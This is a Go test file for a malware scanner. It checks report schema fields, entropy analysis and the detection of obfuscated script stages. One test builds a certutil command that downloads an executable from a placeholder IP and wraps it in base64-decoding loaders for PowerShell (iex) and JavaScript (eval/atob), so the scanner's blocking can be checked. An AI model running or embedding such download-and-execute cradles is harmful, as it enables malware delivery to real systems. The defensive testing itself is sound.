package main

import (
	"bytes"
	"encoding/base64"
	"strings"
	"testing"
	"unicode/utf16"
)

func TestV2ReportSchemaAnalysis(t *testing.T) {
	r := avScanBytes(t, "plain.txt", []byte("alpha beta gamma\n"), nil)
	if r.ReportVersion != 2 || r.EngineVersion == "" || r.RulesetVersion == "" {
		t.Fatalf("missing v2 schema fields: %+v", r)
	}
	if r.Stats == nil || r.Stats.Files != 1 || r.Stats.Bytes != 17 || r.Stats.Findings != 0 {
		t.Fatalf("bad v2 stats: %+v", r.Stats)
	}
	if len(r.Files) != 1 || r.Files[0].Analysis == nil {
		t.Fatalf("missing per-file v2 analysis")
	}
	an := r.Files[0].Analysis
	if an.EntropyScope != "full" || an.EntropyBits <= 0 || an.EntropyBits > 8 {
		t.Fatalf("bad entropy analysis: %+v", an)
	}
	// Entropy must be deterministic and sample-scoped for a >16 MiB stream.
	big := bytes.Repeat([]byte("q"), avSampleLimit+avChunkSize)
	rb := avScanBytes(t, "big.txt", big, nil)
	if rb.Files[0].Analysis == nil || rb.Files[0].Analysis.EntropyScope != "sample_16m" || rb.Files[0].Analysis.EntropyBits != 0 {
		t.Fatalf("bad streamed analysis: %+v", rb.Files[0].Analysis)
	}
	if rb.Stats == nil || rb.Stats.Bytes != uint64(len(big)) {
		t.Fatalf("bad streamed stats: %+v", rb.Stats)
	}
}

func v2B64UTF16(s string) string {
	u := utf16.Encode([]rune(s))
	b := make([]byte, 0, len(u)*2)
	for _, v := range u {
		b = append(b, byte(v), byte(v>>8))
	}
	return base64.StdEncoding.EncodeToString(b)
}

func TestV2ScriptObfuscationStages(t *testing.T) {
	payload := "certutil -urlcache -f http://203.0.113.5/a.exe a.exe"
	ps := "$b = [Convert]::FromBase64String('" + v2B64UTF16(payload) + "'); iex ([Text.Encoding]::Unicode.GetString($b))"
	r := avScanBytes(t, "stage.ps1", []byte(ps), nil)
	if !hasFinding(r, "SCRIPT_OBFUSCATED_STAGE", "stage.ps1", "decoded stage 1") || !r.blocked() {
		t.Fatalf("missing PS decoded-stage finding: %+v", r.Findings)
	}
	if r.Files[0].Analysis == nil || r.Files[0].Analysis.Scripts == nil || r.Files[0].Analysis.Scripts.Stages == 0 || r.Stats.DecodedStages == 0 {
		t.Fatalf("missing script stage analysis: %+v", r.Files[0].Analysis)
	}
	foundMeta := false
	for _, f := range r.Findings {
		if f.Rule == "SCRIPT_OBFUSCATED_STAGE" && f.Stage == "decoded:1" && f.Confidence == "high" && f.Category == "malware" {
			foundMeta = true
		}
	}
	if !foundMeta {
		t.Fatalf("missing v2 finding metadata: %+v", r.Findings)
	}
	js := "eval(atob('" + base64.StdEncoding.EncodeToString([]byte(payload)) + "'))"
	rj := avScanBytes(t, "stage.js", []byte(js), nil)
	if !hasFinding(rj, "SCRIPT_OBFUSCATED_STAGE", "stage.js", "decoded stage 1") || !rj.blocked() {
		t.Fatalf("missing JS decoded-stage finding: %+v", rj.Findings)
	}
	// Benign script mentions/string literals must remain clear and create no
	// decoded-stage finding (source fixture stays in a string literal).
	benign := "echo 'certutil example in docs only'\n# curl example\n"
	rbn := avScanBytes(t, "benign.sh", []byte(benign), nil)
	if rbn.blocked() || rbn.state() != "clear" || hasFinding(rbn, "SCRIPT_OBFUSCATED_STAGE", "benign.sh", "") {
		t.Fatalf("benign script false positive: %+v", rbn.Findings)
	}
	_ = strings.TrimSpace
}
